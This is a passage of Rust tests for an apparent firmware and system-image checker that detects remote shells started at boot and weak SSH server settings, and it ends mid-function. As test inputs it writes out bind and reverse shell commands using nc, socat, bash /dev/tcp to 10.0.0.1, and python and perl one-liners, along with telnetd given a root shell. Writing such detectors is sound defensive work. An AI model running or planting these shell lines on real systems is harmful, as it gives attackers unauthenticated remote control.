use super::*;

const REMOTE: &str = "no-remote-shell-at-boot";

#[test]
fn the_first_program_has_to_start() {
    let little = good();
    let rule = "init-can-start";
    assert_eq!(with(&little, rule), ["pass"]);
    little.link("/sbin/init", "/lib/systemd/systemd");
    assert!(why(&little, rule).contains("`/lib/systemd`"));
    little.link("/sbin/init", "/sbin/init");
    assert!(why(&little, rule).contains("leads to itself"));
    little.link("/sbin/init", "/etc/start");
    little.file("/etc/start", 0o644, "#!/bin/sh\n");
    assert!(why(&little, rule).contains("may not be started"));
    little.file("/etc/start", 0o755, "#!/bin/ksh\n");
    assert!(why(&little, rule).contains("`/bin/ksh`"));
    little.file("/etc/start", 0o755, "#!/bin/sh\n");
    assert_eq!(with(&little, rule), ["pass"]);
    let needs = Make {
        needed: vec!["libgone.so.1".to_string()],
        ..linked()
    };
    little.file("/etc/start", 0o755, needs.bytes());
    assert!(why(&little, rule).contains("`libgone.so.1`"));
    little.file("/etc/start", 0o755, "text");
    assert!(why(&little, rule).contains("neither a program"));
    // The kernel is told to start another one.
    little.file(
        "/boot/cmdline.txt",
        0o644,
        "root=/dev/mmcblk0p2 init=/bin/first\n",
    );
    assert_eq!(with(&little, rule), ["/bin/first"]);
    assert!(why(&little, rule).contains("/boot/cmdline.txt"));
}

#[test]
fn telnet_is_found_in_every_way_to_start_it() {
    let inittab = |line: &str| {
        let little = good();
        little
            .link("/bin/telnetd", "busybox")
            .link("/bin/nc", "busybox")
            .link("/bin/inetd", "busybox")
            .file("/usr/bin/python3", 0o755, linked().bytes())
            .file("/usr/bin/perl", 0o755, linked().bytes())
            .file("/usr/bin/wetty", 0o755, linked().bytes())
            .file(
                "/etc/inittab",
                0o644,
                format!("::sysinit:/etc/init.d/rcS\n{line}\n"),
            );
        little
    };
    for (line, found) in [
        ("::respawn:/bin/telnetd -F -l /bin/sh", "telnetd"),
        ("::once:telnetd", "telnetd"),
        ("::once:busybox telnetd -l /bin/login", "telnetd"),
        (
            "tty1:2345:respawn:/bin/sh -c 'nc -l -p 23 -e /bin/sh'",
            "nc",
        ),
        ("::once:sh -i | nc -l -p 23", "nc"),
        ("::once:/bin/sh -i >/dev/tcp/10.0.0.1/99", "sh"),
        (
            "::once:python3 -c 'import socket,pty;s=socket.socket();pty.spawn(\"/bin/sh\")'",
            "python3",
        ),
        (
            "::once:/usr/bin/perl -e 'use Socket;socket(S,2,1,6);exec(\"/bin/sh -i\");'",
            "perl",
        ),
        ("::respawn:wetty --port 3000", "wetty"),
    ] {
        let little = inittab(line);
        assert_eq!(
            with(&little, REMOTE),
            [format!("/etc/inittab: {found}")],
            "{line}"
        );
    }
    for line in [
        "#::respawn:/bin/telnetd",
        "::shutdown:/bin/telnetd",
        "::once:echo telnetd",
        "::once:killall telnetd",
        "::once:/bin/gone/telnetd",
        "::once:nc -z host 80",
        "::respawn:/bin/httpd -f",
        "::once:python3 -c 'import socket;print(socket.gethostname())'",
        "::once:python3 -c 'import os;os.execv(\"/bin/sh\",[])'",
        "::respawn:wetty --ssl-key /etc/a --ssl-cert /etc/b",
    ] {
        assert_eq!(with(&inittab(line), REMOTE), ["pass"], "{line}");
    }
    // What was looked for is said, also where nothing was found.
    let note = of(&inittab("").look(None), REMOTE).note.clone();
    let note = note.unwrap_or_default();
    assert!(
        note.contains("programs by their names, such as `telnetd`"),
        "{note}"
    );
    // A program that is not there starts nothing.
    let little = inittab("::respawn:telnetd");
    little.remove("/bin/telnetd");
    assert_eq!(with(&little, REMOTE), ["pass"]);
    // Scripts, and what they read and start.
    let little = inittab("");
    little
        .file(
            "/etc/init.d/rcS",
            0o755,
            "#!/bin/sh\nfor i in /etc/init.d/S??*; do $i start; done\n",
        )
        .file(
            "/etc/init.d/S50net",
            0o755,
            "#!/bin/sh\n. /etc/default/net\ncase $1 in start) $DAEMON $ARGS;; esac\n",
        )
        .file(
            "/etc/default/net",
            0o644,
            "DAEMON=/bin/telnetd\nARGS='-l /bin/sh'\n",
        );
    assert_eq!(with(&little, REMOTE), ["/etc/init.d/S50net: telnetd"]);
    // One that waits for connections, and only when it is started.
    let little = inittab("");
    little.file(
        "/etc/inetd.conf",
        0o644,
        "#ftp stream tcp nowait root ftpd ftpd\n\
         telnet stream tcp nowait root /bin/telnetd telnetd\n",
    );
    assert_eq!(with(&little, REMOTE), ["pass"]);
    little.file("/etc/inittab", 0o644, "::respawn:inetd -f\n");
    assert_eq!(with(&little, REMOTE), ["/etc/inetd.conf: telnetd"]);
}

pub(super) fn with_systemd() -> Little {
    let little = good();
    let units = "/usr/lib/systemd/system";
    little
        .file("/usr/lib/systemd/systemd", 0o755, linked().bytes())
        .link("/sbin/init", "/usr/lib/systemd/systemd")
        .file(
            &format!("{units}/basic.target"),
            0o644,
            "[Unit]\nDescription=x\n",
        )
        .file(
            &format!("{units}/multi-user.target"),
            0o644,
            "[Unit]\nRequires=basic.target\n",
        )
        .link(&format!("{units}/default.target"), "multi-user.target")
        .link("/usr/sbin/telnetd", "/bin/busybox")
        .file(
            &format!("{units}/telnet.socket"),
            0o644,
            "[Socket]\nAccept=yes\n",
        )
        .file(
            &format!("{units}/telnet@.service"),
            0o644,
            "[Service]\nExecStart=-/usr/sbin/telnetd -i\n",
        );
    little
}

#[test]
fn units_count_only_when_they_are_started() {
    let little = with_systemd();
    // An inittab means nothing to systemd.
    little.file("/etc/inittab", 0o644, "::respawn:/usr/sbin/telnetd\n");
    assert_eq!(says(&little, None, REMOTE), ["pass"]);
    little.link(
        "/etc/systemd/system/multi-user.target.wants/telnet.socket",
        "/usr/lib/systemd/system/telnet.socket",
    );
    let found = ["/usr/lib/systemd/system/telnet@.service: telnetd"];
    assert_eq!(says(&little, None, REMOTE), found);
    // An old script counts unless there is a unit for it.
    let little = with_systemd();
    little
        .file("/etc/init.d/net", 0o755, "#!/bin/sh\n/usr/sbin/telnetd\n")
        .link("/etc/rc3.d/S20net", "../init.d/net");
    assert_eq!(says(&little, None, REMOTE), ["/etc/init.d/net: telnetd"]);
    little.file("/usr/lib/systemd/system/net.service", 0o644, "[Service]\n");
    assert_eq!(says(&little, None, REMOTE), ["pass"]);
}

#[test]
fn a_first_program_nobody_knows_is_no_pass() {
    let little = good();
    little
        .remove("/etc/inittab")
        .remove("/etc/init.d")
        .remove("/sbin/init")
        .file("/sbin/init", 0o755, linked().bytes());
    let rules = little.look(None);
    let rule = of(&rules, REMOTE);
    assert_eq!(rule.outcome, Outcome::Pass);
    assert!(rule.note.as_ref().unwrap().contains("no such server"));
    little.link("/bin/telnetd", "busybox");
    assert_eq!(says(&little, None, REMOTE), ["not_answered"]);
}

const TIGHT: &str = "PermitRootLogin no\nPasswordAuthentication no\nMACs hmac-sha2-256\n\
    MaxAuthTries 3\nLoginGraceTime 1m\nMaxStartups 10:30:60\nClientAliveInterval 300\n\
    DisableForwarding yes\nAllowUsers dev\n";

#[test]
fn an_ssh_server_is_held_against_every_row() {
    let rule = "ssh-server-settings";
    let little = with_ssh(TIGHT);
    assert_eq!(with(&little, rule), ["pass"]);
    let rules = little.look(Some(&declared()));
    // All but the one about tries: without passwords there is nothing to try.
    assert_eq!(of(&rules, rule).held.len(), 22);
    let little = with_ssh("PermitEmptyPasswords yes\nCiphers aes256-ctr,3des-cbc\n");
    let rules = little.look(Some(&declared()));
    let result = of(&rules, rule);
    let rows: Vec<&str> = result
        .findings
        .iter()
        .filter_map(|f| f.row.as_deref())
        .collect();
    assert_eq!(
        rows[..4],
        [
            "PermitEmptyPasswords",
            "PasswordAuthentication",
            "PermitRootLogin",
            "Ciphers"
        ]
    );
    let severities: Vec<_> = result.findings.iter().map(|f| f.severity).collect();
    assert_eq!(
        severities[1..3],
        [None, Some(crate::catalogue::Severity::Medium)]
    );
    assert!(result.findings[0].references[0].starts_with("ETSI EN 304 626 V1.0.1 (draft): "));
    // Only for some, and that is enough.
    let little = with_ssh(&format!(
        "{TIGHT}Match User dev\nPasswordAuthentication yes\n"
    ));
    assert_eq!(with(&little, rule), ["PasswordAuthentication"]);
}

#[test]
fn passwords_over_ssh_are_for_a_declaration_to_allow() {
    let rule = "ssh-server-settings";
    let little =
        with_ssh(&TIGHT.replace("PasswordAuthentication no", "PasswordAuthentication yes"));
    assert_eq!(with(&little, rule), ["PasswordAuthentication"]);
    assert_eq!(says(&little, None, rule), ["pass"]);
    let mut system = declared();
    let www = system.accounts.get_mut("www").unwrap();
    www.login = crate::system::Login::Password;
    assert_eq!(says(&little, Some(&system), rule), ["pass"]);
    // Asked for by way of PAM.
    let little = with_ssh(&format!("{TIGHT}UsePAM yes\n"));
    assert_eq!(with(&little, rule), ["KbdInteractiveAuthentication"]);
    // Root with a key, as declared.
    let by_key = TIGHT
        .replace("PermitRootLogin no", "PermitRootLogin prohibit-password")
        .replace("AllowUsers dev", "AllowUsers dev root");
    let little = with_ssh(&by_key);
    assert_eq!(with(&little, rule), ["PermitRootLogin"]);
    let mut system = declared();
    system.accounts.get_mut("root").unwrap().login = crate::system::Login::Key;
    assert_eq!(says(&little, Some(&system), rule), ["pass"]);
}

#[test]
fn dropbear_is_judged_by_how_it_is_started() {
    let rule = "ssh-server-settings";
    let little = good();
    little.link("/usr/sbin/dropbear", "/bin/busybox");
    assert_eq!(with(&little, rule), ["not_answered"]);
    little.file(
        "/etc/inittab",
        0o644,
        "::respawn:/usr/sbin/dropbear -F -s -w\n",
    );
    assert_eq!(with(&little, rule), ["pass"]);
    little.file(
        "/etc/inittab",
        0o644,
        "::respawn:/usr/sbin/dropbear -F -B\n",
    );
    assert_eq!(
        with(&little, rule),
        [
            "PermitEmptyPasswords",
            "PasswordAuthentication",
            "PermitRootLogin"
        ]
    );
}

#[test]
fn settings_without_a_server_do_not_count() {
    let little = good();
    little.file("/etc/ssh/sshd_config", 0o600, "PermitEmptyPasswords yes\n");
    assert_eq!(with(&little, "ssh-server-settings"), ["not_applicable"]);
}

/// It is known by its name, wherever it lies; where its settings are may only
/// be known to itself. Then there is no answer, and never "does not apply".
#[test]
fn an_ssh_server_that_lies_somewhere_else_is_one() {
    const RULE: &str = "ssh-server-settings";
    let little = good();
    little
        .file("/etc/init.d/sshd", 0o755, "#!/bin/sh\n")
        .file("/etc/pam.d/sshd", 0o644, "auth required pam_unix.so\n")
        .file(
            "/opt/ssh/etc/sshd_config",
            0o600,
            "PermitEmptyPasswords yes\n",
        );
    assert_eq!(with(&little, RULE), ["not_applicable"]);
    // Another one may be there all the same.
    little.file("/usr/sbin/tinysshd", 0o755, linked().bytes());
    let said = of(&little.look(None), RULE).clone().note.unwrap();
    assert!(said.contains("another name was not looked for"), "{said}");
    let own = "/opt/ssh/sbin/sshd";
    little.file(own, 0o755, linked().bytes());
    let answer = |little: &Little| of(&little.look(None), RULE).clone();
    let without = answer(&little);
    assert_eq!(without.outcome, Outcome::NotAnswered);
    assert!(without.note.unwrap().contains("`/opt/ssh/sbin/sshd`"));
    let says = [&linked().bytes()[..], b"\0/opt/ssh/etc/sshd_config\0"].concat();
    little.file(own, 0o755, says);
    assert!(with(&little, RULE).contains(&"PermitEmptyPasswords".to_string()));
    // The usual one is asked, and the other is named; one that starts too would
    // have to be asked as well.
    little.file("/usr/sbin/sshd", 0o755, linked().bytes()).file(
        "/etc/ssh/sshd_config",
        0o600,
        "PermitRootLogin no\n",
    );
    let both = answer(&little);
    let is = |row: &str| both.held.iter().any(|one| one == row);
    assert!(
        is("PermitEmptyPasswords") && is("PermitRootLogin"),
        "{both:?}"
    );
    assert!(both.note.unwrap().contains("`/opt/ssh/sbin/sshd`"));
    little.file("/etc/init.d/rcS", 0o755, format!("#!/bin/sh\n{own} -D\n"));
    assert!(answer(&little).held.is_empty());
    // One that nothing here starts.
    let little = good();
    little.file("/opt/bin/dropbear", 0o755, linked().bytes());
    assert_eq!(with(&little, RULE), ["not_answered"]);
}

/// Debian keeps the crontabs of accounts in a directory below the one others
/// keep them in: that one is no crontab itself.
#[test]
fn a_directory_among_the_crontabs_is_looked_into_and_is_none_itself() {
    let little = with_systemd();
    little
        .file("/usr/sbin/cron", 0o755, linked().bytes())
        .file(
            "/usr/lib/systemd/system/cron.service",
            0o644,
            "[Service]\nExecStart=/usr/sbin/cron -f\n",
        )
        .link(
            "/etc/systemd/system/multi-user.target.wants/cron.service",
            "/usr/lib/systemd/system/cron.service",
        )
        .dir("/var/spool/cron/crontabs", 0o1730)
        .dir("/etc/cron.daily/old", 0o755);
    assert_eq!(says(&little, None, REMOTE), ["pass"]);
    let table = "/var/spool/cron/crontabs/root";
    little.file(table, 0o600, "@reboot /usr/sbin/telnetd -l /bin/sh\n");
    assert_eq!(says(&little, None, REMOTE), [format!("{table}: telnetd")]);
}

/// `x.service` that starts this file.
fn starting(path: &str, says: &[u8]) -> Little {
    let little = with_systemd();
    little
        .file(path, 0o755, says)
        .file(
            "/usr/lib/systemd/system/x.service",
            0o644,
            format!("[Service]\nExecStart={path}\n"),
        )
        .link(
            "/etc/systemd/system/multi-user.target.wants/x.service",
            "/usr/lib/systemd/system/x.service",
        );
    little
}

/// Nobody can say by reading what a script for no shell does. That a name
/// stands in it can be said, and no more than that.
#[test]
fn a_name_in_a_script_for_no_shell_is_found_and_no_more_is_said() {
    let path = "/usr/local/sbin/start-it";
    for (language, code) in [
        ("python3", "os.execv(\"/usr/sbin/telnetd\", [\"x\"])"),
        (
            "python3",
            "subprocess.run(['nc', '-l', '-p', '23', '-e', 'sh'])",
        ),
        ("perl", "exec '/usr/sbin/telnetd -l /bin/sh';"),
        ("lua", "os.execute(\"telnetd -l /bin/sh\")"),
        ("awk", "BEGIN { system(\"telnetd\") }"),
        ("ucode", "system([ 'telnetd', '-l' ]);"),
    ] {
        let little = starting(path, format!("#!/usr/bin/{language}\n{code}\n").as_bytes());
        let server = if code.contains("nc") && !code.contains("telnetd") {
            "nc"
        } else {
            "telnetd"
        };
        assert_eq!(
            says(&little, None, REMOTE),
            [format!("{path}: {server}")],
            "{code}"
        );
        let rules = little.look(None);
        let why = &of(&rules, REMOTE).findings[0].why;
        assert!(why.starts_with("The name stands in this file"), "{why}");
        assert!(!why.contains("shell") && !why.contains("login"), "{why}");
    }
    for nothing in [
        "# instead of telnetd",
        "-- telnetd was here",
        "import telnetdlib, my_telnetd",
        "nc = count(x)",
        "print('nothing')",
    ] {
        let little = starting(path, format!("#!/usr/bin/python3\n{nothing}\n").as_bytes());
        assert_eq!(says(&little, None, REMOTE), ["pass"], "{nothing}");
    }
}

/// The same for a compiled program, whoever brought it.
#[test]
fn a_name_in_a_program_of_nobodys_is_found() {
    let path = "/usr/local/sbin/start-it";
    let program = |text: &str| [&linked().bytes()[..], b"\0", text.as_bytes(), b"\0"].concat();
    let little = starting(path, &program("/usr/sbin/telnetd"));
    assert_eq!(says(&little, None, REMOTE), [format!("{path}: telnetd")]);
    // One that is many in one has all of their names in it.
    let little = starting(path, &program("BusyBox v1.36.1\0telnetd\0ftpd"));
    assert_eq!(says(&little, None, REMOTE), ["pass"]);
    // Who registered it changes nothing.
    let little = starting(path, &program("/usr/sbin/telnetd"));
    register(&little, &[path]);
    assert_eq!(says(&little, None, REMOTE), [format!("{path}: telnetd")]);
    // Words that are no command: a rule for a sandbox, a name in a list.
    for nothing in [
        "# Allow using netcat as client.\n/{,usr/}bin/nc{,.openbsd} ixr,\n",
        "libtelnetd",
        "/etc/telnetd.conf",
        "xnc -l",
        "vsftpd.conf(5)",
    ] {
        let little = starting(path, &program(nothing));
        assert_eq!(says(&little, None, REMOTE), ["pass"], "{nothing}");
    }
    for command in [
        "exec nc -l -p 23 -e /bin/sh",
        "/bin/sh -c '/usr/bin/socat x'",
    ] {
        let little = starting(path, &program(command));
        assert_ne!(says(&little, None, REMOTE), ["pass"], "{command}");
    }
}

/// A package database that says a package brought these files.
fn register(little: &Little, files: &[&str]) {
    little
        .file(
            "/var/lib/dpkg/status",
            0o644,
            "Package: x\nStatus: install ok installed\nVersion: 1\n",
        )
        .file("/var/lib/dpkg/info/x.list", 0o644, files.join("\n") + "\n");
}

/// Files that only a known first program reads say nothing about what one of
/// somebody's own starts, whatever lies about.
#[test]
fn what_nobody_reads_is_no_evidence_for_a_first_program_of_ones_own() {
    let own = |name: &str, says: &[u8]| {
        let little = with_systemd();
        little.file(name, 0o755, says).link("/sbin/init", name);
        little
    };
    let program = linked().bytes();
    let little = own("/usr/sbin/own-init", &program);
    let without = of(&little.look(None), REMOTE).clone();
    assert_eq!(without.outcome, Outcome::NotAnswered, "{without:?}");
    assert!(without
        .note
        .as_ref()
        .unwrap()
        .contains("What `/sbin/init` starts is not known here"));
    let lie_about = |little: &Little, line: &str| {
        little
            .file("/etc/inittab", 0o644, format!("::sysinit:{line}\n"))
            .file("/etc/init.d/rcS", 0o755, format!("#!/bin/sh\n{line}\n"))
            .file("/etc/rc.local", 0o755, format!("#!/bin/sh\n{line}\n"))
            .file("/etc/service/x/run", 0o755, format!("#!/bin/sh\n{line}\n"))
            .file("/etc/dinit.d/x", 0o644, format!("command = {line}\n"))
            .file("/etc/cron.d/x", 0o644, format!("@reboot root {line}\n"));
    };
    for line in ["/bin/true", "/usr/sbin/telnetd -l /bin/sh"] {
        lie_about(&little, line);
        assert_eq!(of(&little.look(None), REMOTE), &without, "{line}");
    }
    // It is BusyBox by what is in it, but it was not made to be its `init`.
    let copy = [&program[..], b"\0BusyBox v1.36.1\0/etc/inittab\0"].concat();
    let little = own("/usr/sbin/own-init", &copy);
    lie_about(&little, "/bin/true");
    assert_eq!(says(&little, None, REMOTE), ["not_answered"]);
    // A script says itself what it starts, and hands over to one that is known.
    let line = "/usr/sbin/telnetd -l /bin/sh";
    let little = own("/etc/start", b"#!/bin/sh\nmount -t proc proc /proc\n");
    lie_about(&little, line);
    assert_eq!(says(&little, None, REMOTE), ["pass"]);
    let little = own(
        "/etc/start",
        b"#!/bin/sh\nmount -t proc proc /proc\nexec busybox init\n",
    );
    lie_about(&little, line);
    assert_eq!(
        says(&little, None, REMOTE),
        [
            "/etc/inittab: telnetd",
            "/etc/init.d/rcS: telnetd",
            "/etc/rc.local: telnetd"
        ]
    );
}

/// A file that is only called `init` is known by what it reads.
#[test]
fn a_first_program_called_init_is_known_by_what_is_in_it() {
    let line = "::respawn:/usr/sbin/telnetd -l /bin/sh\n";
    for (text, found) in [
        ("INIT: version\0/etc/inittab", "/etc/inittab: telnetd"),
        ("BusyBox v1.36.1", "/etc/inittab: telnetd"),
        ("/sbin/procd", "/etc/inittab: telnetd"),
        ("nothing of the kind", "not_answered"),
    ] {
        let little = with_systemd();
        little
            .remove("/sbin/init")
            .file(
                "/sbin/init",
                0o755,
                [&linked().bytes()[..], b"\0", text.as_bytes()].concat(),
            )
            .file("/etc/inittab", 0o644, line);
        assert_eq!(says(&little, None, REMOTE), [found], "{text}");
    }
}

fn note(little: &Little) -> String {
    let rules = little.look(None);
    of(&rules, REMOTE).note.clone().unwrap_or_default()
}

/// What an ordinary system has, and what is no finding and costs no answer.
///
/// A connector on a socket that is a file joins two programs of this system:
/// nobody comes in over the network.
#[test]
fn a_connector_on_a_file_is_no_remote_shell() {
    let of = |line: &str| {
        let little = with_systemd();
        let text = "\0/bin/netcat\0usage: nc -l\0";
        little
            .file(
                "/usr/bin/netcat",
                0o755,
                [&linked().bytes()[..], text.as_bytes()].concat(),
            )
            .link("/usr/bin/nc", "netcat")
            .link("/usr/bin/ncat", "netcat")
            .file("/usr/bin/socat", 0o755, linked().bytes())
            .remove("/bin/sh")
            .file("/bin/sh", 0o755, linked().bytes())
            .file(
                "/usr/lib/systemd/system/x.service",
                0o644,
                format!("[Service]\nExecStart={line}\n"),
            )
            .link(
                "/etc/systemd/system/multi-user.target.wants/x.service",
                "/usr/lib/systemd/system/x.service",
            );
        says(&little, None, REMOTE)
    };
    for line in [
        // The stages of cloud-init wait for each other like this.
        "sh -c 'echo \"start\" | nc -Uu -W1 /run/x/a.sock -s /run/x/a-return.sock | sh'",
        "nc -lkU /run/x.sock -e /bin/sh",
        "ncat --unixsock -l /run/x.sock -e /bin/sh",
        "socat UNIX-LISTEN:/run/x.sock,fork EXEC:/bin/sh",
        "socat EXEC:/bin/sh unix-connect:/run/x.sock",
        "socat -d -d -t 5 ABSTRACT-LISTEN:x EXEC:/bin/sh,pty",
    ] {
        assert_eq!(of(line), ["pass"], "{line}");
    }
    for (line, server) in [
        ("nc -lu -p 23 -e /bin/sh", "nc"),
        ("sh -c 'nc 10.0.0.1 23 | sh'", "nc"),
        ("nc -l -sU -p 23 -e /bin/sh", "nc"),
        ("socat TCP-LISTEN:23,fork EXEC:/bin/sh", "socat"),
        ("socat EXEC:/bin/sh openssl:10.0.0.1:23", "socat"),
        ("socat VSOCK-LISTEN:23 SYSTEM:sh", "socat"),
    ] {
        assert_eq!(
            of(line),
            [format!("/usr/lib/systemd/system/x.service: {server}")],
            "{line}"
        );
    }
}

/// Who gets the shell, and what of it, stands in the words of the command.
#[test]
fn who_gets_the_shell_is_told_by_the_command() {
    let of = |line: &str| {
        let little = with_systemd();
        for program in ["nc", "socat", "ttyd", "telnetd", "gotty"] {
            little.file(&format!("/usr/bin/{program}"), 0o755, linked().bytes());
        }
        little
            .file(
                "/usr/lib/systemd/system/x.service",
                0o644,
                format!("[Service]\nExecStart={line}\n"),
            )
            .link(
                "/etc/systemd/system/multi-user.target.wants/x.service",
                "/usr/lib/systemd/system/x.service",
            );
        let rules = little.look(None);
        let rule = super::of(&rules, REMOTE);
        rule.findings
            .first()
            .map(|one| one.why.clone())
            .unwrap_or_default()
    };
    for (line, says) in [
        (
            "nc -l -p 23 -e /bin/sh",
            "whoever reaches it needs no password",
        ),
        (
            "nc 10.0.0.1 23 -e /bin/sh",
            "with another machine by itself",
        ),
        (
            "socat TCP:10.0.0.1:23 EXEC:/bin/sh",
            "with another machine by itself",
        ),
        (
            "socat TCP-LISTEN:23,fork \"EXEC:/bin/sh /opt/x.sh\"",
            "over the network to `/opt/x.sh`",
        ),
        (
            "bash -c 'bash -i >& /dev/tcp/10.0.0.1/23 0>&1'",
            "neither is on the disk",
        ),
    ] {
        assert!(of(line).contains(says), "{line}: {}", of(line));
    }
    for line in [
        // What a script says goes out, and nothing comes in.
        "sh -c 'sh /opt/x.sh | nc 10.0.0.1 2003'",
        "nc -l -s 127.0.0.1 -p 23 -e /bin/sh",
        "socat TCP-LISTEN:23,bind=127.0.0.1,fork EXEC:/bin/sh",
        "socat TCP:localhost:23 EXEC:/bin/sh",
        "ttyd -i lo /bin/sh",
        "ttyd -i /run/ttyd.sock /bin/sh",
        "gotty -a 127.0.0.1 /bin/sh",
        "telnetd -F -b 127.0.0.1",
    ] {
        assert_eq!(of(line), "", "{line}");
    }
    let asks =
        "/bin/true\n[Unit]\nConditionPathExists=/etc/x\n[Service]\nExecStart=/usr/bin/telnetd";
    assert!(
        of(asks).contains("only if the conditions in its unit are met"),
        "{}",
        of(asks)
    );
}

/// Without a first program the kernel does what it can.
#[test]
fn what_starts_without_a_first_program_is_said() {
    let rule = "init-can-start";
    let little = good();
    little.remove("/sbin/init");
    let says = why(&little, rule);
    assert!(
        says.contains("nothing on the disk tells the kernel"),
        "{says}"
    );
    assert!(says.contains("starts `/bin/sh` then"), "{says}");
    little.file("/usr/lib/systemd/systemd", 0o755, linked().bytes());
    assert!(why(&little, rule).contains("Only an initial memory disk with systemd in it"));
    // The form of programs for small processors.
    little.file("/sbin/init", 0o755, "bFLT\0\0\0\x04");
    assert_eq!(with(&little, rule), ["pass"]);
}

/// What a compiled program does is outside of what the rule says, whoever
/// starts it and whoever brought it.
#[test]
fn a_compiled_generator_is_named_and_costs_no_answer() {
    let place = "/usr/lib/systemd/system-generators";
    let little = with_systemd();
    let path = format!("{place}/own-generator");
    little.file(&path, 0o755, linked().bytes()).file(
        &format!("{place}/systemd-fstab-generator"),
        0o755,
        linked().bytes(),
    );
    let rules = little.look(None);
    let result = of(&rules, REMOTE);
    assert_eq!(result.outcome, Outcome::Pass, "{result:?}");
    let note = result.note.as_deref().unwrap_or_default();
    assert!(
        note.contains("1 program writes units at the start: `"),
        "{note}"
    );
    assert!(note.contains(&path) && !note.contains("fstab"), "{note}");
}

/// What a file is does not depend on who registered it.
#[test]
fn without_the_package_database_the_answers_are_the_same() {
    let own = "/usr/local/sbin/start-it";
    let generator = "/usr/lib/systemd/system-generators/zz";
    let system = |text: &str| {
        let little = starting(own, &[&linked().bytes()[..], text.as_bytes()].concat());
        little.file(generator, 0o755, linked().bytes());
        little
    };
    for text in ["\0/usr/sbin/telnetd\0", "\0nothing\0"] {
        let answers = |little: &Little| {
            let rules = little.look(None);
            ["no-remote-shell-at-boot", "system-files-owned-by-root"].map(|id| {
                let one = of(&rules, id);
                (one.outcome, one.note.clone(), format!("{:?}", one.findings))
            })
        };
        let without = answers(&system(text));
        let little = system(text);
        register(&little, &[own, generator]);
        assert_eq!(answers(&little), without, "{text}");
        assert_ne!(without[0].0, Outcome::NotAnswered);
    }
}

/// `. "./$(basename $file)"` names a file only once it runs.
#[test]
fn a_path_that_is_not_whole_is_no_file() {
    for line in [
        "cd /etc/x; for file in $(ls); do . \"./$(basename $file)\"; done",
        ". \"$(which more)\"",
        ". /etc/",
        "sh \"$1\"",
        "sh ./",
    ] {
        let script = format!("#!/bin/sh\n{line}\nexit 0\n");
        let little = starting("/usr/local/sbin/start-it", script.as_bytes());
        little.dir("/etc/default/start-it", 0o755);
        assert_eq!(
            says(&little, None, REMOTE),
            ["pass"],
            "{line}: {}",
            note(&little)
        );
    }
}

/// A kernel, an image: nobody starts it as a script, whatever its size is.
#[test]
fn what_is_no_text_is_not_read_as_a_script() {
    let little = starting(
        "/usr/local/sbin/start-it",
        b"#!/bin/sh\nfor kernel in /boot/vmlinuz-*; do $kernel; done\n",
    );
    for (path, head) in [
        ("/boot/vmlinuz-1", &b"MZ\0\0"[..]),
        ("/boot/vmlinuz-2", b"\x1f\x8b\0\0"),
    ] {
        little.file(path, 0o755, head);
        let file = std::fs::OpenOptions::new()
            .write(true)
            .open(little.path(path));
        file.unwrap().set_len(17 * 1024 * 1024).unwrap();
    }
    assert_eq!(says(&little, None, REMOTE), ["pass"], "{}", note(&little));
    // A script that is too long is one all the same.
    let long = ["#!/bin/sh\n", &"# more\n".repeat(17 * 1024 * 1024 / 7)].concat();
    little.file("/boot/vmlinuz-3", 0o755, long);
    assert!(note(&little).contains("/boot/vmlinuz-3"));
}

/// Shells drop a zero byte and go on. Only in its first line it makes most of
/// them take a file for a program, unless they are told to read it.
#[test]
fn a_zero_byte_hides_nothing() {
    let more = "/usr/local/lib/more";
    let of = |line: &str, says_it: &str, shell: &str| {
        let little = starting(
            "/usr/local/sbin/start-it",
            format!("#!/bin/sh\n{line}\n").as_bytes(),
        );
        little
            .file(more, 0o755, says_it)
            .file("/bin/dash", 0o755, linked().bytes())
            .file("/bin/busybox", 0o755, linked().bytes())
            .link("/bin/sh", shell);
        says(&little, None, REMOTE)
    };
    let found = [format!("{more}: telnetd")];
    let first = "\0\n/usr/sbin/telnetd -l /bin/sh\n";
    let later = "echo x\n/usr/sbin/tel\0netd -l /bin/sh\n";
    for line in [format!("sh {more}"), format!(". {more}"), more.to_string()] {
        assert_eq!(of(&line, later, "dash"), found, "{line}");
        assert_eq!(of(&line, first, "busybox"), found, "{line}");
    }
    assert_eq!(of(&format!(". {more}"), first, "dash"), found);
    // This shell does not start it. That the name stands in it is said.
    assert_eq!(of(more, first, "dash"), found);
}

/// A server in a branch is started only there, and the finding says where. That
/// it is started in any case counts for more, wherever that stands.
#[test]
fn a_server_in_a_branch_is_found_with_what_it_hangs_on() {
    let why = |script: &str| {
        let path = "/usr/local/sbin/start-it";
        let little = starting(path, format!("#!/bin/sh\n{script}\n").as_bytes());
        let rules = little.look(None);
        let findings = &of(&rules, REMOTE).findings;
        assert_eq!(findings.len(), 1, "{script}: {findings:?}");
        assert_eq!(findings[0].what, format!("{path}: telnetd"));
        findings[0].why.clone()
    };
    let hangs = "It is started only where `[ -e /run/open ]` succeeds.";
    assert!(why("[ -e /run/open ] && telnetd -l /bin/sh").ends_with(hangs));
    let each_time = why("[ -e /run/open ] && telnetd\ntelnetd -l /bin/sh");
    assert!(!each_time.contains("only where"), "{each_time}");
    let nobody = why("open() {\n  telnetd -l /bin/sh\n}\ntrue");
    let hangs = "Nothing is seen to call the function `open` that it stands in.";
    assert!(nobody.ends_with(hangs), "{nobody}");
}

/// `a='eval "$a"; eval "$a"'` never comes to an end.
#[test]
fn a_script_that_starts_itself_again_and_again_is_read_for_a_while() {
    let script = format!(
        "#!/bin/sh\na='{}'\neval \"$a\"\n",
        "eval \"$a\"; ".repeat(10)
    );
    let path = "/usr/local/sbin/start-it";
    let before = Work::begin();
    let little = starting(path, script.as_bytes());
    assert_eq!(says(&little, None, REMOTE), ["not_answered"]);
    assert!(note(&little).contains(path), "{}", note(&little));
    assert!(before.seconds() < 60, "{}", before.seconds());
}

/// The way from the first script to the last one may be long: every one is
/// read, and shells in shells are counted anew in each.
#[test]
fn scripts_that_start_scripts_are_followed() {
    let path = |number: usize| format!("/usr/local/lib/step-{number}");
    let little = starting(&path(0), format!("#!/bin/sh\n{}\n", path(1)).as_bytes());
    for number in 1..16 {
        let next = format!("#!/bin/sh\neval \"sh -c '{}'\"\n", path(number + 1));
        little.file(&path(number), 0o755, next);
    }
    little.file(
        &path(16),
        0o755,
        "#!/bin/sh\n/usr/sbin/telnetd -l /bin/sh\n",
    );
    assert_eq!(
        says(&little, None, REMOTE),
        [format!("{}: telnetd", path(16))]
    );
}

/// What only runs when the kernel is told a word for it: a menu for repairs, a
/// unit with a condition. The line says that it is not.
#[test]
fn what_waits_for_a_word_on_the_kernels_line() {
    let units = "/usr/lib/systemd/system";
    let base = |line: &str| {
        let little = with_systemd();
